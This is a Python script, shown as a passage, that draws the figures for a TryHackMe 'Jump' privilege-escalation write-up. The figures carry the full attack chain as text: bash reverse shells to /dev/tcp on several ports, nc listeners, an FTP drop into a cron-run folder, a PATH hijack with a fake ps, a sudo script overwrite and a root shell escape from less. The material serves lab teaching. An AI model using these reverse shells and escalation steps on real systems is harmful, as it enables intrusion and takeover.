"""Generates the figures of this write-up with the Python standard library only.
usage: python make_assets.py
Writes banner.svg, handoff-rows.svg, ftp-drop.svg, path-hijack.svg, sudo-hops.svg, patch-panel.svg.
Byte counts in the figures are computed from the payload text and checked against the screenshots
(55 bytes uploaded by ftp, 55 bytes for the fake ps). Palette: night indigo, lime, magenta, cyan, violet and amber."""
import html
import os

HERE = os.path.dirname(os.path.abspath(__file__))
SANS = "'Segoe UI','Helvetica Neue',Arial,sans-serif"
MONO = "Consolas,'SFMono-Regular','Courier New',monospace"
BG1, BG2 = '#0b0a1f', '#1b1546'
INK, MUTE, DIM = '#efeaff', '#a59fc9', '#5d5890'
LIME, MAG, CYAN, VIO, AMB, ANON = '#c8ff3a', '#ff3f9e', '#38d8ff', '#8c7bff', '#ffc23a', '#8f89c4'
CARD = '#120f2e'

# identities of the chain and their colours
ID_COL = {'anonymous': ANON, 'recon_user': CYAN, 'dev_user': VIO, 'monitor_user': LIME, 'ops_user': AMB, 'root': MAG}

# payloads, as typed in the screenshots
SHELL_L1 = '#!/bin/bash\n'
SHELL_L2 = 'bash -i >& /dev/tcp/10.128.116.8/%d 0>&1\n'
assert len((SHELL_L1 + SHELL_L2 % 4444).encode()) == 55   # ftp: "55 bytes sent"
assert len((SHELL_L1 + SHELL_L2 % 6666).encode()) == 55   # ls -l: the fake ps is 55 bytes


def esc(s):
    return html.escape(str(s), quote=False)


def shade(hexcol, f):
    h = hexcol.lstrip('#')
    r, g, b = (int(h[i:i + 2], 16) for i in (0, 2, 4))
    return '#%02x%02x%02x' % (int(r * f), int(g * f), int(b * f))


def T(x, y, s, size=14, fill=INK, weight='normal', anchor='start', fam=SANS, op=1):
    return ('<text x="%.1f" y="%.1f" font-family="%s" font-size="%s" font-weight="%s" fill="%s" fill-opacity="%s" '
            'text-anchor="%s">%s</text>') % (x, y, fam, size, weight, fill, op, anchor, esc(s))


def M(x, y, s, size=12, fill=INK, weight='normal', anchor='start', op=1):
    return T(x, y, s, size, fill, weight, anchor, MONO, op)


def R(x, y, w, h, fill='none', stroke=None, sw=1.2, rx=10, op=1, extra=''):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<rect x="%.1f" y="%.1f" width="%.1f" height="%.1f" rx="%s" fill="%s" fill-opacity="%s"%s %s/>' % (x, y, w, h, rx, fill, op, st, extra)


def L(x1, y1, x2, y2, stroke, sw=1.5, dash=None, op=1, extra=''):
    d = ' stroke-dasharray="%s"' % dash if dash else ''
    return '<line x1="%.1f" y1="%.1f" x2="%.1f" y2="%.1f" stroke="%s" stroke-width="%s" stroke-opacity="%s"%s stroke-linecap="round" %s/>' % (x1, y1, x2, y2, stroke, sw, op, d, extra)


def P(d, fill='none', stroke=None, sw=1.5, op=1, extra='', anim=''):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<path d="%s" fill="%s" fill-opacity="%s"%s stroke-linecap="round" stroke-linejoin="round" %s>%s</path>' % (d, fill, op, st, extra, anim)


def C(cx, cy, r, fill='none', stroke=None, sw=1.2, op=1):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<circle cx="%.1f" cy="%.1f" r="%.1f" fill="%s" fill-opacity="%s"%s/>' % (cx, cy, r, fill, op, st)


def pill(x, y, w, h, label, color, tc='#0b0a1f', size=12):
    return R(x, y, w, h, color, None, 0, h / 2) + M(x + w / 2, y + h / 2 + size * 0.36, label, size, tc, 'bold', 'middle')


def flow(dur='1.4s'):
    return '<animate attributeName="stroke-dashoffset" from="0" to="-26" dur="%s" repeatCount="indefinite"/>' % dur


def marker(i, color):
    return ('<marker id="%s" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">'
            '<path d="M0,0 L10,5 L0,10 z" fill="%s"/></marker>') % (i, color)


def svg(w, h, body, title):
    return ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 %d %d" width="%d" height="%d" role="img" aria-label="%s">\n'
            '<defs>\n<linearGradient id="bg" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="%s"/><stop offset="1" stop-color="%s"/></linearGradient>\n'
            '<pattern id="dots" width="26" height="26" patternUnits="userSpaceOnUse"><circle cx="2" cy="2" r="1.2" fill="#ffffff" fill-opacity="0.07"/></pattern>\n'
            '<pattern id="hatch" width="8" height="8" patternUnits="userSpaceOnUse" patternTransform="rotate(45)"><rect width="8" height="8" fill="%s" fill-opacity="0.10"/><line x1="0" y1="0" x2="0" y2="8" stroke="%s" stroke-width="3" stroke-opacity="0.45"/></pattern>\n'
            '<clipPath id="all"><rect width="%d" height="%d" rx="18"/></clipPath>\n%s\n%s\n%s\n%s\n</defs>\n'
            '<g clip-path="url(#all)">\n<rect width="%d" height="%d" fill="url(#bg)"/><rect width="%d" height="%d" fill="url(#dots)"/>\n%s\n</g>\n</svg>\n') % (
        w, h, w, h, esc(title), BG1, BG2, DIM, DIM, w, h, marker('mg', MAG), marker('lm', LIME), marker('cy', CYAN), marker('mu', MUTE), w, h, w, h, body)


def card(x, y, w, h, col, op=0.0):
    return R(x, y, w, h, CARD, col, 1.6, 12) + (R(x, y, w, h, col, None, 0, 12, op) if op else '')


# ================================================================ banner: stepping stones
def slab(x, y, col, hw=50, hd=25, h=22):
    top = [(x, y - h - hd), (x + hw, y - h), (x, y - h + hd), (x - hw, y - h)]
    left = [(x - hw, y - h), (x, y - h + hd), (x, y + hd), (x - hw, y)]
    right = [(x, y - h + hd), (x + hw, y - h), (x + hw, y), (x, y + hd)]

    def poly(pts, fill):
        return '<polygon points="%s" fill="%s" stroke="#000" stroke-opacity="0.35" stroke-width="1" stroke-linejoin="round"/>' % (
            ' '.join('%.1f,%.1f' % p for p in pts), fill)
    return poly(left, shade(col, .55)) + poly(right, shade(col, .38)) + poly(top, col)


def banner():
    W, H = 1200, 440
    names = ['anonymous', 'recon_user', 'dev_user', 'monitor_user', 'ops_user', 'root']
    b = [T(60, 86, 'TRYHACKME: JUMP', 44, LIME, '800'),
         T(62, 122, 'FIVE HOPS FROM ANONYMOUS FTP TO ROOT', 17, INK, '800'),
         T(62, 150, 'Linux privesc  /  four service accounts  /  one trust chain', 15, MUTE),
         pill(60, 206, 96, 28, '5 FLAGS', LIME), pill(166, 206, 92, 28, '5 HOPS', CYAN), pill(268, 206, 104, 28, '20 SHOTS', MAG),
         M(60, 422, 'exploitcartel', 15, DIM, 'bold')]
    xs = [500 + 118 * i for i in range(6)]
    ys = [345 - 34 * i for i in range(6)]
    for i in range(5):
        sx, sy = xs[i], ys[i] - 28
        ex, ey = xs[i + 1], ys[i + 1] - 28
        col = ID_COL[names[i + 1]]
        b.append(P('M %.1f,%.1f Q %.1f,%.1f %.1f,%.1f' % (sx, sy, (sx + ex) / 2, min(sy, ey) - 56, ex, ey), 'none', col, 2.4, 0.95,
                   'stroke-dasharray="7 6" marker-end="url(#%s)"' % {LIME: 'lm', CYAN: 'cy', MAG: 'mg'}.get(col, 'mu'), flow()))
    for i in range(6):
        col = ID_COL[names[i]]
        b.append(slab(xs[i], ys[i], col))
        b.append(M(xs[i], ys[i] + 47, names[i], 13, col, 'bold', 'middle'))
        b.append(M(xs[i], ys[i] + 64, 'START' if i == 0 else 'FLAG %d' % i, 11, MUTE, 'normal', 'middle'))
    # flag on the last stone
    fx, fy = xs[5], ys[5] - 22
    b.append(L(fx, fy, fx, fy - 46, INK, 2.2))
    b.append(P('M %.1f,%.1f L %.1f,%.1f L %.1f,%.1f z' % (fx, fy - 46, fx + 26, fy - 38, fx, fy - 28), LIME, None, 0, 1))
    return svg(W, H, '\n'.join(b), 'Six isometric stepping stones rising to the right, one for each account from anonymous to root, joined by jump arcs')


# ================================================================ handoff rows
def handoff():
    W, H = 1000, 770
    b = [T(40, 50, 'EVERY HOP IS THE SAME TRICK: WRITE HERE, SOMEONE STRONGER RUNS IT', 21, INK, '800'),
         T(40, 76, 'the account on the right of one row is the account on the left of the next row', 14.5, MUTE)]
    for x, w, lab in ((40, 210, 'WHO WRITES'), (325, 350, 'THE WEAK SPOT'), (750, 210, 'WHO RUNS IT')):
        b.append(M(x, 112, lab, 12, DIM, 'bold'))
    rows = [('anonymous', 'FTP login, no password', 'uploads', 'incoming/  (FTP root)', 'drwxrwxrwx, world-writable', 'cron runs whatever is dropped in it', 'cron job', 'recon_user', 'FLAG 1'),
            ('recon_user', 'its group may write the file', 'overwrites', '/opt/dev/backup.sh', '-rwxrwxr-x dev_user dev_user', 'run by a scheduled job', 'timed job', 'dev_user', 'FLAG 2'),
            ('dev_user', 'owns the folder /opt/dev/bin', 'plants a ps', '/opt/dev/bin/ps', 'first folder in the service PATH', '-rwxrwxr-x dev_user, 55 bytes', 'timer', 'monitor_user', 'FLAG 3'),
            ('monitor_user', 'owns deploy_helper.sh', 'overwrites', '/opt/app/deploy_helper.sh', 'called by deploy.sh', 'sudo -u ops_user, NOPASSWD', 'sudo', 'ops_user', 'FLAG 4'),
            ('ops_user', 'may run less as root', 'types !', '/usr/bin/less', '(root) NOPASSWD in sudo -l', 'a pager can start a shell', 'sudo less', 'root', 'FLAG 5')]
    for i, (wr, wsub, verb, f1, f2, f3, how, run, flag) in enumerate(rows):
        y = 124 + i * 120
        wc, rc = ID_COL[wr], ID_COL[run]
        b.append(card(40, y, 210, 92, wc, 0.10))
        b.append(M(58, y + 36, wr, 16, wc, 'bold'))
        b.append(M(58, y + 60, wsub, 11, INK))
        b.append(M(58, y + 80, 'HOP %d' % (i + 1), 10.5, MUTE, 'bold'))
        b.append(L(252, y + 46, 322, y + 46, wc, 2.4, '6 5', 1, 'marker-end="url(#%s)"' % {LIME: 'lm', CYAN: 'cy', MAG: 'mg'}.get(wc, 'mu')))
        b.append(M(287, y + 34, verb, 10.5, wc, 'bold', 'middle'))
        b.append(R(325, y, 350, 92, CARD, AMB, 1.6, 12))
        b.append(R(325, y, 350, 92, 'url(#hatch)', None, 0, 12, 0.5))
        b.append(M(343, y + 32, f1, 15, INK, 'bold'))
        b.append(M(343, y + 56, f2, 11.5, AMB, 'bold'))
        b.append(M(343, y + 76, f3, 11.5, MUTE))
        b.append(L(677, y + 46, 747, y + 46, rc, 2.4, '6 5', 1, 'marker-end="url(#%s)"' % {LIME: 'lm', CYAN: 'cy', MAG: 'mg'}.get(rc, 'mu')))
        b.append(M(712, y + 34, how, 10, rc, 'bold', 'middle'))
        b.append(card(750, y, 210, 92, rc, 0.14))
        b.append(M(768, y + 36, run, 16, rc, 'bold'))
        b.append(M(768, y + 60, 'shell as ' + run, 11, INK))
        b.append(pill(768, y + 68, 64, 18, flag, rc, size=10))
        if i < 4:
            b.append(P('M 855,%d L 855,%d' % (y + 96, y + 118), 'none', rc, 2, 0.9, 'stroke-dasharray="3 4"'))
    b.append(M(40, 742, 'the five weak spots are all ordinary files and rules: nothing needed an exploit, only write access and patience', 12.5, MUTE))
    return svg(W, H, '\n'.join(b), 'Five rows, each with the account that writes, the weak file or rule, and the account that runs it')


# ================================================================ ftp drop
def ftp_drop():
    W, H = 1000, 700
    b = [T(40, 50, 'HOP 1: THE FTP DROP BOX AND THE CRON JOB THAT EMPTIES IT', 21, INK, '800'),
         T(40, 76, 'anonymous FTP may write into incoming/, and a cron job runs every file it finds there', 14.5, MUTE)]
    # A: attackbox terminal
    b.append(card(40, 100, 290, 270, CYAN, 0.06))
    b.append(M(56, 124, 'ATTACKBOX  10.128.116.8', 12, CYAN, 'bold'))
    lines = ["# cat > /tmp/recon_shell.sh << 'EOF'", '#!/bin/bash', 'bash -i >& /dev/tcp/10.128.116.8/4444 0>&1', 'EOF',
             '# ftp 10.128.178.18', 'Name: anonymous', '230 Login successful.', 'ftp> cd incoming', 'ftp> put /tmp/recon_shell.sh recon_shell.sh', '226 Transfer complete.', '55 bytes sent']
    for i, s in enumerate(lines):
        col = MUTE if s.startswith(('#', 'ftp>', 'Name')) and not s.startswith('#!') else INK
        if s.startswith('bash -i') or s.startswith('#!'):
            col = CYAN
        if s.startswith('55 bytes'):
            col = LIME
        b.append(M(56, 148 + i * 19, s, 10.2, col, 'bold' if col in (CYAN, LIME) else 'normal'))
    # B: ftp server
    b.append(card(385, 100, 230, 270, AMB, 0.06))
    b.append(M(401, 124, 'TARGET  10.128.178.18', 12, AMB, 'bold'))
    b.append(M(401, 150, 'vsftpd 3.0.5', 13, INK, 'bold'))
    b.append(M(401, 170, 'anonymous login allowed (230)', 10.5, MUTE))
    b.append(R(405, 214, 190, 20, '#05040f', MUTE, 1.4, 6))
    b.append(R(447, 192, 70, 44, INK, None, 0, 4, 0.92))
    b.append(M(482, 210, '55 B', 12, '#0b0a1f', 'bold', 'middle'))
    b.append(M(482, 226, 'recon_shell.sh', 8.5, '#0b0a1f', 'normal', 'middle'))
    b.append(R(405, 232, 190, 6, '#05040f', None, 0, 3))
    b.append(M(500, 262, 'incoming/', 16, AMB, 'bold', 'middle'))
    b.append(M(500, 284, 'drwxrwxrwx  115  123', 11, INK, 'normal', 'middle'))
    b.append(pill(420, 296, 160, 22, '[NSE: writeable]', AMB, size=10.5))
    b.append(M(500, 346, 'a drop box open to everyone', 10.5, MUTE, 'normal', 'middle'))
    # C: cron + result
    b.append(card(670, 100, 290, 270, LIME, 0.06))
    b.append(M(686, 124, 'CRON ON THE TARGET', 12, LIME, 'bold'))
    b.append(C(722, 178, 34, 'none', LIME, 2.4))
    for k in range(12):
        import math
        a = math.radians(k * 30)
        b.append(L(722 + 28 * math.sin(a), 178 - 28 * math.cos(a), 722 + 32 * math.sin(a), 178 - 32 * math.cos(a), LIME, 1.6))
    b.append(L(722, 178, 722, 156, LIME, 2.6))
    b.append(L(722, 178, 740, 186, LIME, 2.6))
    b.append(C(722, 178, 3, LIME))
    b.append(M(770, 166, 'runs every file', 12.5, INK, 'bold'))
    b.append(M(770, 184, 'found in incoming/', 12.5, INK, 'bold'))
    b.append(M(686, 236, 'recon_user@tryhackme-2404:~$', 10.8, LIME, 'bold'))
    b.append(M(686, 256, 'cat ~/flag.txt', 10.8, INK))
    b.append(M(686, 276, 'THM{5a3f1c92-7b4e-4d91-8c2a-', 10.8, LIME, 'bold'))
    b.append(M(686, 294, '1f6e9b2a4c11}', 10.8, LIME, 'bold'))
    b.append(M(686, 336, 'the script runs with the rights', 10.5, MUTE))
    b.append(M(686, 352, 'of the account that owns the cron job', 10.5, MUTE))
    # arrows
    b.append(L(332, 220, 383, 220, CYAN, 2.4, '6 5', 1, 'marker-end="url(#cy)"'))
    b.append(M(357, 208, 'put', 11, CYAN, 'bold', 'middle'))
    b.append(L(617, 220, 668, 220, LIME, 2.4, '6 5', 1, 'marker-end="url(#lm)"'))
    b.append(M(642, 208, 'cron', 11, LIME, 'bold', 'middle'))
    b.append(P('M 815,372 C 815,418 185,418 185,372', 'none', MAG, 2.6, 1, 'stroke-dasharray="8 6" marker-end="url(#mg)"', flow()))
    b.append(M(500, 434, 'the script opens a reverse shell: listener on :4444 gets the connection', 12, MAG, 'bold', 'middle'))
    # payload strip
    b.append(M(40, 462, 'THE PAYLOAD, BYTE BY BYTE', 13, INK, 'bold'))
    l1, l2 = len(SHELL_L1.encode()), len((SHELL_L2 % 4444).encode())
    total = l1 + l2
    assert total == 55
    w1 = 920 * l1 / total
    b.append(R(40, 474, w1 - 3, 46, CYAN, None, 0, 8, 0.2)); b.append(R(40, 474, w1 - 3, 46, 'none', CYAN, 1.6, 8))
    b.append(M(40 + (w1 - 3) / 2, 495, '#!/bin/bash', 11.5, CYAN, 'bold', 'middle'))
    b.append(M(40 + (w1 - 3) / 2, 512, '%d bytes' % l1, 10.5, MUTE, 'normal', 'middle'))
    b.append(R(40 + w1, 474, 920 - w1, 46, MAG, None, 0, 8, 0.2)); b.append(R(40 + w1, 474, 920 - w1, 46, 'none', MAG, 1.6, 8))
    b.append(M(40 + w1 + (920 - w1) / 2, 495, 'bash -i >& /dev/tcp/10.128.116.8/4444 0>&1', 13, MAG, 'bold', 'middle'))
    b.append(M(40 + w1 + (920 - w1) / 2, 512, '%d bytes, a reverse shell back to the AttackBox' % l2, 10.5, MUTE, 'normal', 'middle'))
    b.append(M(500, 546, '%d + %d = %d bytes: the same number vsftpd printed after the put' % (l1, l2, total), 12, LIME, 'bold', 'middle'))
    # facts
    facts = [('listener', 'nc -lvnp 4444'), ('connection', 'from 10.128.178.18 port 38816'), ('prompt', 'recon_user@tryhackme-2404')]
    for i, (k, v) in enumerate(facts):
        x = 40 + i * 313
        b.append(R(x, 572, 294, 50, CARD, DIM, 1.2, 10))
        b.append(M(x + 14, 592, k, 10.5, DIM, 'bold'))
        b.append(M(x + 14, 610, v, 12, INK, 'bold'))
    b.append(M(40, 652, 'the screenshot shows two puts (ports 60756 and 64435), both 55 bytes: the file was uploaded twice', 11.5, MUTE))
    b.append(M(40, 674, 'bash: no job control in this shell: it is a raw reverse shell with no terminal, which matters again at the less hop', 11.5, MUTE))
    return svg(W, H, '\n'.join(b), 'The AttackBox uploads a 55 byte script through anonymous FTP into incoming, cron runs it, and a reverse shell returns to the listener')


# ================================================================ PATH hijack
def path_hijack():
    W, H = 1000, 730
    b = [T(40, 50, 'HOP 3: THE FIRST FOLDER IN THE PATH DECIDES WHICH ps RUNS', 21, INK, '800'),
         T(40, 76, 'healthcheck calls ps without a full path, and its PATH starts in a folder dev_user owns', 14.5, MUTE)]
    # unit
    b.append(card(40, 96, 440, 182, LIME, 0.05))
    b.append(M(58, 120, 'healthcheck.service + timer', 12, LIME, 'bold'))
    unit = [('[Service]', MUTE, 'normal'), ('Type=simple', INK, 'normal'), ('User=monitor_user', LIME, 'bold'),
            ('Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin', MAG, 'bold'), ('ExecStart=/usr/local/bin/healthcheck', INK, 'normal'),
            ('[Timer]  OnBootSec=30  OnUnitActiveSec=60', MUTE, 'normal')]
    for i, (s, col, wt) in enumerate(unit):
        b.append(M(58, 148 + i * 22, s, 11.5, col, wt))
    # script
    b.append(card(520, 96, 440, 182, AMB, 0.05))
    b.append(M(538, 120, '/usr/local/bin/healthcheck', 12, AMB, 'bold'))
    scr = ['#!/bin/bash', 'while true; do', '  ps aux | grep -v grep', '  sleep 5', 'done']
    for i, s in enumerate(scr):
        b.append(M(538, 150 + i * 24, s, 13, INK, 'bold' if i == 2 else 'normal'))
    b.append(pill(742, 190, 180, 24, '<- no absolute path', MAG, size=11))
    # lookup lane
    b.append(M(40, 316, 'WHERE THE SERVICE LOOKS FOR ps, LEFT TO RIGHT', 13, INK, 'bold'))
    slots = [('1', '/opt/dev/bin', MAG, True), ('2', '/usr/local/bin', DIM, False), ('3', '/usr/bin', DIM, False)]
    for i, (n, d, col, hit) in enumerate(slots):
        x = 40 + i * 320
        b.append(R(x, 332, 280, 124, CARD, col, 2.2 if hit else 1.2, 12))
        if not hit:
            b.append(R(x, 332, 280, 124, 'url(#hatch)', None, 0, 12, 0.7))
        b.append(C(x + 24, 358, 13, col if hit else '#0b0a1f', col, 1.6))
        b.append(M(x + 24, 363, n, 13, '#0b0a1f' if hit else DIM, 'bold', 'middle'))
        b.append(M(x + 48, 363, d, 14, INK if hit else MUTE, 'bold'))
        if hit:
            b.append(M(x + 18, 392, 'ps', 20, MAG, 'bold'))
            b.append(M(x + 18, 414, '-rwxrwxr-x  dev_user dev_user  55 B', 10.8, INK))
            b.append(M(x + 18, 432, 'FOUND FIRST: runs as monitor_user', 11.5, MAG, 'bold'))
        elif i == 1:
            b.append(M(x + 18, 400, 'holds healthcheck itself', 11.5, MUTE))
            b.append(M(x + 18, 420, 'never searched for ps', 11.5, MUTE))
        else:
            b.append(M(x + 18, 400, 'where the system ps would be', 11.5, MUTE))
            b.append(M(x + 18, 420, 'never reached', 11.5, MUTE))
        if i < 2:
            b.append(L(x + 284, 394, x + 316, 394, MUTE, 2, '5 4', 0.8, 'marker-end="url(#mu)"'))
    b.append(M(40, 480, 'drwxr-xr-x dev_user dev_user /opt/dev/bin: dev_user owns it, so it may plant a file in the first folder of monitor_user\'s PATH', 11.2, MUTE))
    # before / after
    b.append(card(40, 504, 440, 182, VIO, 0.05))
    b.append(M(58, 528, 'THE FILE, BEFORE AND AFTER', 12, VIO, 'bold'))
    b.append(M(58, 554, 'before', 11, DIM, 'bold'))
    b.append(M(120, 554, '-rw-rw-r--  dev_user  62 B  Apr 26 2026', 11.3, INK))
    b.append(M(120, 572, 'not executable', 10.5, MUTE))
    b.append(M(58, 600, 'after', 11, MAG, 'bold'))
    b.append(M(120, 600, '-rwxrwxr-x  dev_user  55 B  Dec 15 15:12', 11.3, INK))
    b.append(M(120, 622, '#!/bin/bash', 11.3, CYAN, 'bold'))
    b.append(M(120, 640, 'bash -i >& /dev/tcp/10.128.116.8/6666 0>&1', 11.3, CYAN, 'bold'))
    b.append(M(120, 664, 'then  chmod +x /opt/dev/bin/ps', 11.3, MAG, 'bold'))
    # processes
    b.append(card(520, 504, 440, 182, LIME, 0.05))
    b.append(M(538, 528, 'ps aux | grep monitor   (user: monitor+)', 12, LIME, 'bold'))
    procs = [('602', '/bin/bash /usr/local/bin/healthcheck', 'the service itself'), ('2187', '/bin/bash /opt/dev/bin/ps aux', 'the fake ps'),
             ('2189', 'bash -i', 'the reverse shell'), ('2302', 'nc -lvnp 7777', 'a stray listener')]
    for i, (pid, cmd, note) in enumerate(procs):
        y = 558 + i * 30
        b.append(M(538, y, pid, 11.5, MAG if pid == '2187' else MUTE, 'bold'))
        b.append(M(584, y, cmd, 11.3, INK, 'bold' if pid in ('2187', '2189') else 'normal'))
        b.append(M(584, y + 14, note, 9.8, DIM))
    return svg(W, H, '\n'.join(b), 'The service unit and script, three folders searched in order where the first holds the fake ps, and the file before and after')


# ================================================================ sudo hops
def sudo_hops():
    W, H = 1000, 700
    b = [T(40, 50, 'HOPS 4 AND 5: TWO SUDO RULES THAT TRUST TOO MUCH', 21, INK, '800'),
         T(40, 76, 'one rule runs a script that calls a file monitor_user owns, the other runs a pager that can start a shell', 14.5, MUTE)]
    # ---- hop 4
    b.append(pill(40, 96, 62, 22, 'HOP 4', AMB, size=11.5))
    b.append(M(112, 112, 'monitor_user  ->  ops_user', 13, AMB, 'bold'))
    xs = [40, 360, 680]
    b.append(card(xs[0], 128, 280, 206, LIME, 0.05))
    b.append(M(xs[0] + 16, 152, 'monitor_user:  sudo -l', 11.8, LIME, 'bold'))
    for i, (s, col, wt) in enumerate([('Matching Defaults entries:', MUTE, 'normal'), ('  env_reset, mail_badpass,', MUTE, 'normal'), ('  use_pty, env_keep+=LESS', MUTE, 'normal'),
                                      ('', INK, 'normal'), ('(ops_user) NOPASSWD:', AMB, 'bold'), ('/usr/local/bin/deploy.sh', AMB, 'bold')]):
        b.append(M(xs[0] + 16, 178 + i * 20, s, 11, col, wt))
    b.append(M(xs[0] + 16, 316, 'the rule trusts the whole script', 10, MUTE))
    b.append(card(xs[1], 128, 280, 206, VIO, 0.05))
    b.append(M(xs[1] + 16, 152, 'deploy.sh  runs as ops_user', 11.8, VIO, 'bold'))
    b.append(M(xs[1] + 16, 172, 'cd /opt/app;  ./deploy_helper.sh', 10.5, INK))
    b.append(M(xs[1] + 16, 196, 'deploy_helper.sh, owned by monitor_user', 10, MUTE, 'bold'))
    b.append(M(xs[1] + 16, 214, 'before', 9.5, DIM, 'bold'))
    for i, s in enumerate(['echo "[+] Deploy helper running"', 'echo "[+] Syncing application files"', 'sleep 2']):
        b.append(M(xs[1] + 70, 214 + i * 15, s, 10, MUTE))
    b.append(M(xs[1] + 16, 266, 'after', 9.5, MAG, 'bold'))
    b.append(M(xs[1] + 16, 282, '#!/bin/bash', 10, CYAN, 'bold'))
    b.append(M(xs[1] + 16, 298, 'bash -i >& /dev/tcp/10.128.116.8/8888 0>&1', 9.6, CYAN, 'bold'))
    b.append(M(xs[1] + 16, 322, 'sudo -u ops_user /usr/local/bin/deploy.sh', 9.6, MAG, 'bold'))
    b.append(card(xs[2], 128, 280, 206, AMB, 0.05))
    b.append(M(xs[2] + 16, 152, 'listener :8888', 11.8, AMB, 'bold'))
    b.append(M(xs[2] + 16, 176, 'Connection received on', 10.5, MUTE))
    b.append(M(xs[2] + 16, 192, '10.128.178.18 46880', 10.5, INK, 'bold'))
    b.append(M(xs[2] + 16, 226, 'ops_user@tryhackme-2404:/opt/app$', 10.3, AMB, 'bold'))
    b.append(M(xs[2] + 16, 246, 'cat /home/ops_user/flag.txt', 10.3, INK))
    b.append(M(xs[2] + 16, 266, 'THM{f7a2c9d1-6e33-4b55-', 10.3, AMB, 'bold'))
    b.append(M(xs[2] + 16, 282, '8d11-9c0a7b2e4d88}', 10.3, AMB, 'bold'))
    b.append(M(xs[2] + 16, 316, 'uid=1004(ops_user) gid=1004(ops_user)', 10, MUTE))
    for x in (322, 642):
        b.append(L(x, 232, x + 36, 232, AMB, 2.4, '6 5', 1, 'marker-end="url(#mu)"'))
    # ---- hop 5
    b.append(pill(40, 366, 62, 22, 'HOP 5', MAG, size=11.5))
    b.append(M(112, 382, 'ops_user  ->  root', 13, MAG, 'bold'))
    b.append(card(xs[0], 398, 280, 206, AMB, 0.05))
    b.append(M(xs[0] + 16, 422, 'ops_user:  sudo -l; id', 11.8, AMB, 'bold'))
    for i, (s, col, wt) in enumerate([('Matching Defaults entries:', MUTE, 'normal'), ('  use_pty, env_keep+=LESS', MUTE, 'normal'), ('', INK, 'normal'),
                                      ('(root) NOPASSWD:', MAG, 'bold'), ('/usr/bin/less', MAG, 'bold'), ('', INK, 'normal'), ('uid=1004(ops_user)', MUTE, 'normal')]):
        b.append(M(xs[0] + 16, 448 + i * 20, s, 11, col, wt))
    # pager window
    b.append(R(xs[1], 398, 280, 206, '#05040f', MAG, 1.8, 12))
    b.append(R(xs[1], 398, 280, 26, MAG, None, 0, 12, 0.22))
    for k, c in enumerate((MAG, AMB, LIME)):
        b.append(C(xs[1] + 18 + k * 18, 411, 5, c))
    b.append(M(xs[1] + 140, 415, 'less  (running as root)', 10.5, INK, 'bold', 'middle'))
    b.append(M(xs[1] + 16, 452, "LESS='' sudo /usr/bin/less /etc/hosts", 10.2, CYAN, 'bold'))
    b.append(M(xs[1] + 16, 476, 'WARNING: terminal is not fully', 10.5, MUTE))
    b.append(M(xs[1] + 16, 492, 'functional', 10.5, MUTE))
    b.append(M(xs[1] + 16, 514, 'Press RETURN to continue', 10.5, MUTE))
    b.append(R(xs[1] + 16, 524, 92, 26, MAG, None, 0, 6, 0.3)); b.append(R(xs[1] + 16, 524, 92, 26, 'none', MAG, 1.6, 6))
    b.append(M(xs[1] + 62, 542, '!/bin/bash', 12, MAG, 'bold', 'middle'))
    b.append(M(xs[1] + 16, 582, 'a command typed in the pager runs as root', 10, MUTE))
    b.append(card(xs[2], 398, 280, 206, MAG, 0.05))
    b.append(M(xs[2] + 16, 422, 'result', 11.8, MAG, 'bold'))
    b.append(M(xs[2] + 16, 448, 'root@tryhackme-2404:/opt/app#', 10.3, MAG, 'bold'))
    b.append(M(xs[2] + 16, 468, 'cat /root/flag.txt', 10.3, INK))
    b.append(M(xs[2] + 16, 490, 'THM{2b8e6c4a-1d55-4f90-', 10.3, MAG, 'bold'))
    b.append(M(xs[2] + 16, 506, 'a3c7-5e9d1b7f6a22}', 10.3, MAG, 'bold'))
    b.append(pill(xs[2] + 16, 540, 148, 24, 'GTFOBins: less', AMB, size=11))
    for x in (322, 642):
        b.append(L(x, 502, x + 36, 502, MAG, 2.4, '6 5', 1, 'marker-end="url(#mg)"'))
    b.append(M(40, 636, 'both sudo lists keep the LESS variable (env_keep+=LESS), and the command that worked starts with LESS=\'\' to blank it', 11.3, MUTE))
    b.append(M(40, 660, 'the raw reverse shell has no terminal, so the write-up first spawns one: python3 -c \'import pty; pty.spawn("/bin/bash")\'', 11.3, MUTE))
    return svg(W, H, '\n'.join(b), 'Two rows of three cards: the deploy script sudo rule and its result, then the less sudo rule, the pager and the root result')


# ================================================================ listener board
def patch_panel():
    W, H = 1000, 700
    b = [T(40, 50, 'THE LISTENER BOARD: ONE PORT PER HOP', 21, INK, '800'),
         T(40, 76, 'every shell comes back to the AttackBox on its own port; the numbers are read from the screenshots', 14.5, MUTE)]
    b.append(M(40, 108, 'ATTACKBOX  10.128.116.8', 12, CYAN, 'bold'))
    b.append(M(960, 108, 'TARGET  10.128.178.18', 12, AMB, 'bold', 'end'))
    rows = [('nc -lvnp 4444', 'recon_user', 'from port 38816  /  group 1588', 'cron runs the FTP upload', 'recon_user'),
            ('nc -lvnp 5555', 'dev_user', 'from port 47360  /  group 1701', 'scheduled job runs backup.sh', 'dev_user'),
            ('nc -lvnp 6666', 'monitor_user', 'from port 42364  /  group 602', 'healthcheck runs the fake ps', 'monitor_user'),
            ('nc -lvnp 6666', 'monitor_user', 'from port 55768  /  group 602', 'after the reconnect', 'monitor_user'),
            ('nc -lvnp 7777', 'stray listener', 'started on the target, ^C', 'no connection', None),
            ('nc -lvnp 8888', 'ops_user', 'from port 46880  /  group 602', 'sudo runs deploy_helper.sh', 'ops_user'),
            ('no listener', 'root', 'less inside the ops_user shell', '!/bin/bash in the pager', 'root')]
    for i, (left, name, sub, via, ident) in enumerate(rows):
        y = 124 + i * 76
        col = ID_COL.get(ident, DIM)
        dead = ident is None
        b.append(R(40, y, 210, 54, CARD, col, 1.6, 10))
        if dead:
            b.append(R(40, y, 210, 54, 'url(#hatch)', None, 0, 10, 0.8))
        b.append(M(56, y + 33, left, 13.5, INK if not dead else MUTE, 'bold'))
        b.append(R(760, y, 200, 54, CARD, col, 1.6, 10))
        b.append(R(760, y, 200, 54, col, None, 0, 10, 0.10))
        b.append(M(774, y + 23, name, 14, col if not dead else MUTE, 'bold'))
